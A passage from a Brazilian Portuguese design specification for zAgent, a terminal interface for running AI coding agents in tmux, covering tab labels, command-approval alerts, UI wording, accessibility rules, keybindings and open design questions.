| z  zagent ▸1  site  api-pag…  Agentes ▸2                   |
|   ^^^^^^^^^^^                                              |
|                                                            |
| z  zagent ▸1 !1  site !1  api-pag…  Agentes ▸2 !2       !2 |
|   ^^^^^^^^^^^^^^                                        ===|
|                                                            |
| z  zagent ▸1  site !1  api-pag…  Agentes ▸2 !1         !!1 |
|              ^^^^^^^^^                                 ====|
|                                                            |
| z < site !1  api-pag…  loja ▸1  Agentes ▸3 !1           !1 |
|                       ^^^^^^^^^                         ===|
|                                                            |
|^ aba atual   = status-right curto   < abas escondidas      |
+------------------------------------------------------------+
```

### 6.3 Rótulos

- O rótulo do projeto é o nome da pasta, com até 8 colunas. Mais que isso: as 7 primeiras colunas e `…` (`api-pagamentos` vira `api-pag…`). O hub calcula o rótulo com `width()` e `truncate()` de `src/core/util/width.ts` e grava em `@ztab`.
- Dois projetos com o mesmo rótulo: o segundo vira `<6 colunas>·2`, o terceiro `·3`, e assim por diante (`app` e `app·2`).
- O hub grava `@zrun` e `@zpend` em toda janela, inclusive com `"0"` (seção 2.7). O formato da aba esconde o contador quando ele é zero.

### 6.4 Aprovação visível em todas as abas

A aprovação pendente aparece em três lugares, para ser vista de qualquer aba:

1. no contador ` !N` da aba do projeto que pediu (e no total da aba `Agentes`, no layout estreito);
2. no `status-right`, sempre visível, com o total global;
3. no selo do cabeçalho de todo monitor (seção 4.2).

O hub grava o `status-right` como texto pronto (`set -g status-right`), a cada mudança na fila e no gancho `client-resized`. A largura usada é a do menor cliente conectado.

| Situação | Cliente com 80 colunas ou mais | Cliente com menos de 80 colunas |
|---|---|---|
| sem aprovação | `Ctrl+b ←→ troca de painel  q no monitor sai`, em `muted` | nada |
| aprovações perigosas | `! 2 aprovações: tecla a no monitor`, em `warn` e negrito | `!2`, em `warn` e negrito |
| ao menos uma catastrófica | `!! 2 aprovações: tecla a no monitor`, em `catastrophic` e negrito | `!!2`, em `catastrophic` e negrito |

O prefixo vem de `tmux show -gv prefix` e é escrito como `Ctrl+b`. Hoje o texto diz "clique para trocar de painel". Ele muda porque nada pode depender do mouse.

### 6.5 Sino

- O monitor do projeto (no layout estreito, a janela `Agentes`) escreve um `BEL` quando chega uma aprovação nova, quando falta 1 minuto para uma aprovação vencer e quando um agente termina (pronto ou erro). No máximo um `BEL` a cada 2 segundos.
- Na janela que não é a atual, o tmux marca a aba com `window-status-bell-style` (seção 2.7). Com `bell-action any` (o padrão do tmux), o terminal de fora também recebe o sino. No Termux, isso pode vibrar o celular.
- O sino só reforça: a mesma informação está sempre no texto das abas e do cabeçalho.

## 7. Textos

### 7.1 Regras

- **Português do Brasil**, frases curtas e diretas, falando com "você". Uma ideia por frase.
- **A tecla diz a ação com um verbo:** `s apagar`, `enter juntar`, `esc voltar`, `1 aprovar`. Nunca "OK", "Sim" ou "Confirmar" sozinhos.
- **Erro:** `✗` + o que aconteceu, depois por que e como resolver. Mensagem do git ou do agente vai citada como veio. Sem culpar a pessoa e sem a palavra "Erro:" antes da frase.
- **Aviso:** `!` + o fato e o que fazer.
- **Sucesso:** `✓` + o que foi feito, no passado (`✓ api juntado em main`), e o próximo passo, se houver.
- **Carregando:** verbo no gerúndio e `…` (`Gerando o diff…`).
- **Confirmação destrutiva:** pergunta com o objeto (`Apagar o trabalho de api?`), lista exata do que some (pasta, branch, commits, arquivos), a consequência (`Não dá para desfazer.`) e as teclas com verbo.
- **Números no padrão brasileiro:** `US$ 0,37`, `1,2k tok`, `+31.204`, tempo em `m:ss`. Plural certo: `1 aprovação`, `2 aprovações`; `1 ação`, `7 ações`.
- **Sem exclamação de entusiasmo.** O `!` é só o símbolo de aviso.
- **Termos técnicos que ficam em inglês:** branch, worktree, commit, diff, push, hook, plugin. "merge" só aparece em comandos do git e no hash do commit de merge (`merge 5d2e9a0`); no resto da interface a palavra é "juntar".

**Vocabulário fixo** (usar sempre o da esquerda):

| Use | Não use |
|---|---|
| juntar (a branch) | mesclar, mergear, integrar (integrar é a tecla `i`) |
| apagar | excluir, deletar, remover |
| parar | matar, encerrar, abortar |
| retomar | continuar, reiniciar (para interrompidos) |
| arquivar | esconder, fechar (para cards) |
| aprovar, recusar | permitir, negar, rejeitar |
| agente paralelo | worker, subagente |
| revisor de comandos | guarda, reviewer (o revisor que decide comandos) |
| revisor da integração | revisor (o agente criado por `i`) |
| projeto | repositório, workspace (na interface) |
| aba | janela (na interface; no tmux é janela) |

### 7.2 Catálogo

Textos novos ou que mudam. `<agente>`, `<projeto>`, `<N>` etc. são trocados pelos valores.

| Onde | Texto |
|---|---|
| portal, título | `Qual agente abrir?` |
| portal, dica da animação | `qualquer tecla mostra o menu   q sai` |
| portal, dica do menu | `↑↓ escolher   enter abrir   q sair` |
| portal, não instalado | `Não achei o <agente>. Instale com:` / `<comando>` / `Enter de novo tenta abrir mesmo assim.` |
| portal, cor | `Cor do portal` / `Vale para o portal, o monitor e as bordas do tmux.` / `↑↓ ver   enter usar   esc voltar` |
| portal, sem cor | `Sem cor (NO_COLOR): o tema vale quando houver cor.` |
| portal, 16 cores | `Neste terminal (16 cores) os temas mudam pouco.` |
| portal, saída sem animação | `zAgent fechado.` |
| modo linha | `Número e enter (enter sozinho = 1, q sai):` / `As configurações precisam de um terminal completo. Edite ~/.zagent/settings.json.` |
| monitor, pequeno | `Aumente a janela (mínimo 40×10).` |
| monitor, vazio | `Nenhum agente neste projeto ainda.` / `Peça ao agente principal, na aba <projeto>, ou tecle n para criar um agente.` |
| monitor, carregando | `Conectando ao hub…` |
| monitor, hub parou | `✗ O hub do zAgent parou.` / `Os agentes pararam junto. O histórico está salvo em .zagent/state/. Feche e abra o zAgent de novo: os agentes aparecem como interrompidos (r retoma).` |
| cabeçalho | `sem conexão` / `reconectando…` / `! <N> aprovações` / `!! <N> aprovações` |
| aviso de interrompidos | `↯ <N> agente(s) parou/pararam quando o zAgent fechou. r retoma.` / curto: `↯ <N> interrompido(s). r retoma.` |
| rodapé, na fila | `<N>º na fila. Até <max> por vez, todas as abas.` |
| rodapé, esperando | `Espera terminar: <agentes>.` |
| rodapé, preparando | `Criando o worktree…` |
| rodapé, interrompido | `Parou quando o zAgent fechou. r retoma.` |
| rodapé, pulado | `Pulado: <agente> terminou com erro.` |
| rodapé, parado | `Parado por você. m manda nova instrução.` |
| rodapé, erro | `Saiu com código <N>.` |
| rodapé, aprovação | `! Esperando você aprovar. Tecle a.` |
| rodapé, revisor | `Revisor de comandos analisando o pedido…` |
| rodapé, juntado | `Juntado em <base> (<hash>). D apaga a branch.` |
| flash, tecla antiga | `A tecla c virou M: juntar com prévia.` |
| flash, `m` fora de hora | `m vale para agentes prontos, com erro ou parados.` |
| flash, `M` rodando | `Espere <agente> terminar ou pare com s.` |
| flash, `D` rodando | `Pare <agente> com s antes de apagar.` |
| flash, `r` fora de hora | `r retoma só agentes interrompidos. Use m.` |
| campo `m` | `Mensagem para <agente> (continua a sessão):` |
| campo `n` | `Novo agente (<agente>, <modelo>). Nome:` / `Tarefa de <nome>:` |
| erros do nome | `✗ Nome reservado: escolha outro.` / `✗ Já existe um agente com esse nome.` / `✗ Use letras minúsculas, números e -, até 24.` |
| sair | `Sair do zAgent?` / `<N> agentes trabalham em <N> projetos e <N> aprovações esperam você. Ao sair, os agentes param e as aprovações são recusadas. Na próxima vez, eles aparecem como interrompidos (r retoma).` / `Para sair sem parar nada: Ctrl+b d.` |
| confirmação nível 2 | `Tecle s para confirmar ou n para cancelar.` |
| confirmação nível 3 | `Digite <palavra> para confirmar.` |
| aprovações, vazio | `Nenhum comando esperando você.` + a política em uso e onde mudar |
| aprovações, invisíveis | `! O comando tem <N> caracteres invisíveis ou de controle, mostrados como \u{…}. Leia com atenção.` |
| aprovações, cortado | `… mais <N> linhas. Tecle enter para ver o comando inteiro antes de aprovar.` / `Veja o comando inteiro antes de aprovar (enter).` |
| aprovações, catastrófico | `Comando catastrófico. Para aprovar, digite aprovar:` |
| aprovações, motivo | `Motivo da recusa (o agente <agente> recebe este texto):` |
| aprovações, respostas | `✓ Aprovado: <comando> (<agente>).` / `Recusado. <agente> recebeu o motivo.` / `Recusado por tempo: <comando> (<agente>).` / `Esse pedido já foi respondido em outra aba.` |
| aprovações, sem hub | `✗ Sem conexão com o hub.` / `Sem o hub, comandos perigosos são recusados.` |
| diff | `Gerando o diff…` / `Sem mudanças: <branch> é igual a <base>.` / `! Diff cortado em 20.000 linhas. Veja tudo com:` / `<agente> ainda não começou: não há o que comparar.` / `! <N> arquivos com mudanças sem commit não aparecem aqui.` |
| juntar | `Não faz push: tudo fica só na sua máquina.` / `✓ <agente> juntado em <base> (merge <hash>).` / `Nada foi enviado (sem push).` |
| juntar, recusas | `✗ Não dá para juntar: <base> tem mudanças não commitadas.` / `✗ Não dá para juntar: o projeto está sem branch (HEAD solto).` / `✗ Não dá para juntar: o projeto já está no meio de um merge.` |
| juntar, conflito | `✗ Juntar <branch> em <base> deu conflito em <N> arquivos. O zAgent desfez tudo (git merge --abort).` / `<base> está como antes.` |
| apagar | `Apagar o trabalho de <agente>?` / `O card sai do monitor. Nada fora de .zagent/ muda.` / `! <branch> NÃO foi juntada. Você vai perder:` / `Não dá para desfazer.` / `Para confirmar, digite o nome do agente (<agente>):` |
| limpeza | `Nada foi apagado ainda.` / `Nunca mexe em agente rodando. Só apaga em .zagent/.` / `Apagar <N> itens juntados?` / `! Entre os marcados há trabalho não juntado:` / `Para confirmar, digite apagar:` / `✓ <N> itens apagados.` / `✗ <item>: o caminho real fica fora de .zagent/ (<caminho>). Não apaguei.` |
| projetos | `Nenhum projeto recente. Digite o caminho de uma pasta e tecle enter.` / `✗ Pasta não encontrada: <caminho>` / `! <caminho> não é um repositório git. Os agentes vão trabalhar direto na pasta, sem isolamento.` / `<projeto> já estava aberto. Mostrando <projeto>.` / `✓ <projeto> aberto.` |
| troca | `Mostrando <projeto> (<i>/<n>).` / `Só há um projeto aberto. Abra outro com o.` |
| configurações | `salvo` / `✗ Não consegui salvar (<código>). Voltou para <valor>.` / `Pelo menos um agente fica no menu.` / `O menu do portal também muda este valor.` / `(nesta sessão: <flag>)` / `A flag vale até fechar o zAgent.` / `A guarda evita acidentes. Não protege contra um agente mal-intencionado.` |
| retomar | `Retomar <agente>. Instrução (enter vazio = continuar):` / instrução padrão enviada ao agente: `Continue a tarefa de onde parou.` / `<agente> não tem sessão salva. Diga o que ele deve fazer (começa do zero no mesmo worktree):` / `Escreva a instrução.` / `✓ <agente> retomado.` / `✗ Não consegui retomar <agente>: <motivo>.` |
| integrar | `Integrar <N> agentes prontos (<nomes>) numa branch nova e abrir um revisor para rodar build e testes?` / `<base> não muda. O revisor gasta tokens.` |
| tmux, status-right | `Ctrl+b ←→ troca de painel  q no monitor sai` / `! <N> aprovações: tecla a no monitor` / `!! <N> aprovações: tecla a no monitor` |

Rótulos de estado que mudam em relação ao `monitor.ts` de hoje: `CONCLUÍDO` vira `PRONTO` e `FALHOU` vira `ERRO`. São mais curtos e cabem melhor em 60 colunas.

## 8. Acessibilidade

Referência: WCAG 2.1 AA, adaptada ao terminal.

### 8.1 Nunca só cor (1.4.1)

| Informação | Além da cor |
|---|---|
| estado do agente | símbolo (`▸ ◔ ◌ ◷ ↯ ↷ ▢ ✗ ✓`) e rótulo em maiúsculas (`RODANDO`…) |
| nível do comando | rótulo `! PERIGOSO` ou `!! CATASTRÓFICO`; o catastrófico também vem em negrito e inverso |
| item escolhido | `❯` no começo da linha, em todos os níveis de cor |
| linha do diff | sinal `+` ou `-` na coluna 1 |
| aprovação pendente | `!` e o número, no cabeçalho, na aba e no `status-right` |
| sucesso, erro e aviso | `✓`, `✗` e `!` no começo da frase |
| aba atual do tmux | fundo `selection` com negrito; nos níveis 0 e 1, inverso |
| selos do card | texto (`! aprovar`, `sem isolamento`, `juntado`, `integração`) |

### 8.2 Contraste (1.4.3 e 1.4.11)

- Texto: 4,5:1 ou mais sobre `bg`, `surface` e `selection`, em todos os temas, nos níveis 3 e 2 (seção 2.3).
- Bordas e moldura: 3:1 ou mais.
- O tema Alto contraste tem texto com 6,5:1 ou mais sobre todos os fundos.
- No nível 1 (16 cores), o contraste depende da paleta do terminal e não dá para garantir. Por isso, nesse nível o zAgent não pinta fundo: o texto fica sobre o fundo que a pessoa escolheu no terminal.

### 8.3 Teclado, foco e tempo (2.1.1, 2.1.2, 2.4.7, 2.2.1)

- Toda ação tem tecla (seção 9). O mouse nunca é necessário.
- Sem armadilha: `esc` sempre volta uma tela, e `Ctrl+C` sempre chega à confirmação de saída. Num campo de texto, `Ctrl+C` cancela o campo, como `esc`.
- O foco é sempre visível: `❯` e a linha com fundo `selection`. O cursor do terminal fica no começo da linha escolhida (seção 2.6).
- Limite de tempo: a aprovação vence em 10 minutos por segurança, porque o agente fica parado esperando. A pessoa pode mudar o prazo de 1 a 60 minutos (seção 5.8). Falta 1 minuto: a contagem fica em `warn` e o sino toca.
- Nenhuma tela muda sozinha de contexto. Atualizações de dados não movem a seleção: o card escolhido continua escolhido, mesmo quando muda de estado.

### 8.4 Leitura linear e leitor de tela

O terminal não tem árvore de acessibilidade, então o texto precisa fazer sentido lido linha a linha, da esquerda para a direita:

- cada linha se explica sozinha: o card diz o estado em palavra (`RODANDO`), não só pelo símbolo;
- a ordem de leitura é a ordem de uso: título, aviso, lista, campo, barra de teclas;
- o cabeçalho usa a forma longa dos contadores (`▸ 1 rodando`) sempre que cabe, e a ajuda (`?`) tem a legenda dos símbolos;
- caixas e linhas (`─ │ ┌`) nunca carregam informação sozinhas;
- o modo linha (`TERM=dumb`) e `NO_COLOR=1` funcionam como alternativa para leitor de tela e para terminais simples.

### 8.5 Largura dos caracteres

Regra: todo símbolo usado no layout tem East Asian Width N (neutro) ou Na (estreito) e ocupa 1 coluna. Caracteres com largura A (ambígua) só aparecem onde um erro de 1 coluna não quebra a tela: linhas de caixa (`─ │ ┌ ┐ └ ┘ ┤ ┬ ━`), `…`, setas nas dicas de tecla (`↑ ↓ ← →`), a arte do portal (`█ ▒ ▓ ·`) e o `→` do quadro. Nada de emoji nem de caracteres W ou F na interface.

Caracteres abaixo de U+0300 (letras acentuadas, `·`, `º`) contam 1 coluna: os terminais e o `width.ts` concordam. Num terminal configurado com "ambíguo = largo" (comum em locais CJK), as linhas de caixa e as setas ficam desalinhadas. O modo ASCII abaixo resolve isso.

Medidas sempre com `width()`, cortes com `truncate()` e quebras com `wrap()`, de `src/core/util/width.ts`. Nunca `.length`.

| Símbolo | Código | Largura (EAW) | Uso | ASCII |
|---|---|---|---|---|
| `▸` | U+25B8 | N | rodando | `*` |
| `◔` | U+25D4 | N | preparando | `+` |
| `◌` | U+25CC | N | na fila | `.` |
| `◷` | U+25F7 | N | esperando | `:` |
| `↯` | U+21AF | N | interrompido | `/` |
| `↷` | U+21B7 | N | pulado | `-` |
| `▢` | U+25A2 | N | parado | `=` |
| `✗` | U+2717 | N | erro | `x` |
| `✓` | U+2713 | N | pronto, sucesso | `v` |
| `❯` | U+276F | N | item escolhido | `>` |
| `↳` | U+21B3 | N | continuação de linha quebrada | `>` |
| `‹ ›` | U+2039, U+203A | N | valor de seletor | `< >` |
| `✦` | U+2726 | N | estrela da arte | `*` |
| `!` `!!` | ASCII | Na | aviso, aprovação | igual |
| `…` | U+2026 | A | corte | `~` |
| `↑ ↓` | U+2191, U+2193 | A | dicas de tecla | `j k` |
| `← →` | U+2190, U+2192 | A | dicas de tecla, quadro | `h l`, `->` |
| `─ │ ┌ ┐ └ ┘` | U+2500… | A | caixas e cards | `- \| + + + +` |

**Modo ASCII:** liga sozinho com `TERM=dumb` e quando o locale não é UTF-8 (`LC_ALL`, `LC_CTYPE` ou `LANG` sem `UTF-8`). Nesse modo, todo símbolo da tabela usa a coluna ASCII.

### 8.6 Texto que vem de fora

Tudo que vem de um agente ou do git passa pelo `sanitize` (`src/core/util/sanitize.ts`) antes de ir à tela:

| Onde | Opções | Efeito |
|---|---|---|
| comando na fila de aprovações | `showInvisible: true` | todo invisível vira marcador `\u{…}`, pintado em inverso com `warn`; nada some |
| ações do card, detalhe, quadro, mensagens de erro do git | padrão | sequências de escape e controles somem; `\r` vira quebra de linha; tab vira espaço |
| diff | `keepTab: true` | tab vira espaços até a próxima coluna múltipla de 4 (seção 5.3) |

Nomes de projeto e de agente também passam pelo `sanitize` antes de ir para a barra do tmux, e lá o `#` vira `##`.

## 9. Teclas

### 9.1 Regras

- Letras são sensíveis a maiúsculas. Minúscula é ação do dia a dia ou que só mostra algo (`d` diff). Maiúscula mexe no git ou apaga (`M` juntar, `D` apagar, `C` limpeza), e sempre pede confirmação.
- Uma tecla tem o mesmo sentido em todas as telas onde aparece: `d` é diff no monitor e na prévia do juntar; `m` é mensagem no monitor e na tela de conflito; `D` é apagar em toda parte.
- Num campo de texto, as letras escrevem: nenhuma tecla de ação vale. Numa confirmação, só valem as teclas da confirmação.
- `esc` volta, nunca confirma e nunca apaga. Na tela principal do monitor, `esc` não faz nada. Assim, um `esc` a mais não fecha o zAgent.
- Teclas globais (fora de campo de texto): `?` ajuda, `a` aprovações, `Ctrl+C` confirmação de saída.
- Teclas que existem hoje continuam, menos `c`, que vira `M` (seção 4.7).

### 9.2 Portal

| Tecla | Onde | Ação |
|---|---|---|
| qualquer tecla | animação | mostra o menu na hora (`enter` fica ignorado por 150 ms) |
| `q`, `Ctrl+C` | animação | sai |
| `↑ ↓`, `k j` | menu, Cor do portal | move a seleção (na Cor do portal, com prévia ao vivo) |
| `enter` | menu | abre o agente ou a tela escolhida |
| `enter` | Cor do portal | usa o tema |
| `esc`, `q` | menu | sai (animação de saída) |
| `esc` | Cor do portal | volta sem mudar o tema |

### 9.3 Monitor

| Tecla | Ação | Hoje |
|---|---|---|
| `↑ ↓`, `k j` | escolher card | igual |
| `tab`, `Shift+tab` | próximo card, card anterior | `tab` já existe |
| `PgUp`, `PgDn` | rolar uma tela | novo |
| `g`, `G` | primeiro card, último card | novo |
| `enter` | abrir ou fechar o detalhe | igual |
| `s` | parar (ou cancelar, na fila, preparando ou esperando) | igual |
| `m` | mensagem para agente pronto, com erro ou parado (continua a sessão) | igual |
| `n` | novo agente | igual |
| `x` | arquivar o card | igual |
| `r` | retomar agente interrompido | novo |
| `d` | ver o diff | novo |
| `M` | juntar, com prévia | novo; substitui `c` |
| `c` | só mostra `A tecla c virou M: juntar com prévia.` | hoje mostra o comando de merge |
| `D` | apagar worktree e branch | novo |
| `C` | limpeza de worktrees e branches | novo |
| `i` | integrar os prontos numa branch nova (agora com confirmação) | igual, sem confirmação |
| `a` | aprovações (fila global) | novo |
| `b` | quadro de mensagens | novo |
| `o` | abrir projeto | novo |
| `[`, `]` | projeto anterior, próximo | novo |
| `,` | configurações | novo |
| `?` | ajuda | novo |
| `q` | sair; confirma só se algo se perde (seção 4.11) | igual, sem confirmação |
| `Ctrl+C` | sempre mostra a confirmação de saída | novo |
| `esc` | nada | — |

### 9.4 Telas novas

| Tela | Teclas |
|---|---|
| Detalhe | as teclas do card; `↑ ↓` `PgUp` `PgDn` `g` `G` rolam; `enter` ou `esc` fecham |
| Quadro | `↑ ↓` `PgUp` `PgDn` `g` `G` rolam; `esc` ou `q` voltam |
| Ajuda | `↑ ↓` rolam; `?` ou `esc` fecham |
| Aprovações | `↑ ↓` (`k j`) escolhem; `1` aprovar; `2` recusar; `3` recusar com motivo; `enter` ver o comando inteiro; `esc` ou `q` voltam |
| Diff | `↑ ↓` (`k j`), `PgUp` `PgDn`, `g` `G` rolam; `tab` e `Shift+tab` mudam de arquivo; `M` juntar; `esc` ou `q` voltam |
| Juntar, prévia | `s` (ou `y`) juntar; `d` ver o diff; `n`, `esc` ou `q` cancelam |
| Juntar, conflito | `m` pedir ao agente; `D` apagar; `esc` voltar |
| Apagar | nível 2: `s` (ou `y`) apagar, `n` ou `esc` cancelar; nível 3: digitar o nome e `enter`, `esc` cancela |
| Limpeza | `↑ ↓` escolhem; `espaço` marca; `D` apaga os marcados; `esc` ou `q` voltam |
| Abrir projeto | letras escrevem o caminho; `↓` vai para a lista; `↑` no primeiro item volta ao campo; `enter` abre; `esc` volta |
| Configurações | `↑ ↓` escolhem; `enter` abre a seção ou edita o texto; `espaço` marca; `← →` mudam o seletor; `tab` alterna seções e campos (110 colunas); `esc` volta |
| Retomar | campo de texto; `enter` retoma; `esc` cancela |
| Integrar | `enter` integra; `esc` cancela |
| Sair | `s` (ou `y`) sai; `n` ou `esc` ficam |

### 9.5 Campos de texto e confirmações

| Tecla | Campo de texto | Confirmação nível 1 | Nível 2 | Nível 3 |
|---|---|---|---|---|
| `enter` | confirma | confirma | só mostra a dica | confirma se a palavra está certa |
| `esc` | cancela | cancela | cancela | cancela |
| `s`, `y` | escrevem | — | confirmam | escrevem |
| `n` | escreve | — | cancela | escreve |
| `backspace`, `Ctrl+U` | apaga um caractere, apaga tudo | — | — | iguais ao campo |
| `← →`, `Home`, `End` | movem o cursor | — | — | iguais ao campo |
| `Ctrl+C` | cancela o campo | cancela | cancela | cancela |

Nos níveis 2 e 3, as teclas dos primeiros 300 ms são ignoradas (seção 5.1).

### 9.6 tmux

O zAgent não muda as teclas do tmux. Na barra e na ajuda, ele cita só estas, com o prefixo real (`tmux show -gv prefix`):

| Tecla | Ação |
|---|---|
| `Ctrl+b ← →` (e `↑ ↓`) | trocar de painel |
| `Ctrl+b n`, `Ctrl+b p` | próxima aba, aba anterior |
| `Ctrl+b z` | zoom no painel |
| `Ctrl+b d` | sair sem parar nada (desanexar a sessão) |

## 10. Fora do escopo e sugestões

Nada desta seção entra na v0.2. Ficam registradas para decidir depois.

**Já marcadas para a v0.3** (decisão do usuário):

- Modo Container: seção "Execução" nas configurações (programa, imagem, rede, login, variáveis), selo de modo no card e rodapé de PREPARANDO `Subindo o container…`.
- Agentes Codex CLI, Gemini CLI, Cursor CLI e personalizado: etiqueta `experimental` no portal, selo `sem guarda` no card (agente sem guarda de comandos), formulário do agente personalizado e o campo "Liberar comandos sem guarda" por agente.

**Sugestões do designer:**

- Tema claro (todos os temas de hoje são escuros).
- Forçar a profundidade de cor nas configurações, para quando a detecção erra.
- Alternar o modo ASCII nas configurações, além da ligação automática.
- Modo leitor de tela: uma linha por card, sem colunas alinhadas.
- Busca com `/` no diff.
- Fechar um projeto pela TUI, sem precisar de `/exit` no agente.
- Escolher o agente (Claude Code ou OpenCode) ao abrir um projeto com `o`.
- Completar o caminho com `tab` no campo de abrir projeto.
- Mandar mensagem para um agente que ainda roda (pelo quadro, com `m`).
- Retomar todos os interrompidos de uma vez.
- Avisar de caracteres parecidos (homóglifos, como letras cirílicas) nos comandos para aprovar.
- Marcar ou desmarcar todos na limpeza.
- Escolher agente e modelo no `n`.
- Mostrar na tela de configurações os campos que na v0.2 ficam só no arquivo (seção 11, item 9).

## 11. Pontos em aberto

1. **`agents.models.<id>.reviewer`.** Assumi que é o modelo do revisor da integração (`i`). Se for o revisor de comandos, o rótulo muda para "Modelo do revisor de comandos" e o campo deixa de ser por agente. Quem define o schema confirma.
2. **`agents.defaultWorker`** só aceita `claude` ou `same`. Não dá para ter principal Claude Code e paralelos OpenCode. A tela segue o schema.
3. **Agentes parados ao sair.** A confirmação de saída diz que, na próxima vez, eles aparecem como interrompidos. O hub precisa gravar esse estado ao sair por `q`.
4. **`/exit` fecha só a aba do projeto.** Falta decidir o que acontece com os agentes paralelos desse projeto. Proposta: param, viram interrompidos, e as aprovações deles são recusadas, como na saída do zAgent.
5. **Rótulos e teclas que mudam:** `CONCLUÍDO` vira `PRONTO`, `FALHOU` vira `ERRO`, `c` vira `M`, e `i` passa a pedir confirmação. Testes e scripts que procuram os textos de hoje precisam mudar junto.
6. **Zoom automático** do painel nas telas cheias abaixo de 80 colunas: confirmar no celular se ajuda ou atrapalha.
7. **16 cores:** o contraste depende da paleta do terminal e não dá para garantir.
8. **`COLORTERM` dentro do tmux:** sem a mudança no launcher (seção 2.5), todo mundo fica em 256 cores. Funciona, mas perde os tons de 24 bits.
9. **Campos que ficam só no arquivo na v0.2:** `guard.reviewer` (agente, modelo e prazo do revisor de comandos), `workers.isolate`, `ui.intro` e `ui.terminalPane`. A lista de seções segue o escopo combinado; confirmar que esses campos não aparecem na tela.
10. **Faixas de valores:** prazo de aprovação com as opções 1, 2, 5, 10, 15, 30 e 60 min, e limite de agentes de 1 a 12. São escolhas de design; o dono do schema pode trocar.
11. **Mudanças no código do C:** a lista da seção 2.8 precisa do aceite do C antes da fase 2.
12. **Rodapé de PREPARANDO:** escrevi `Criando o worktree…` porque, sem Container, preparar é criar o worktree. Se houver outras etapas (instalar dependências, por exemplo), o rodapé deve dizer a etapa atual.
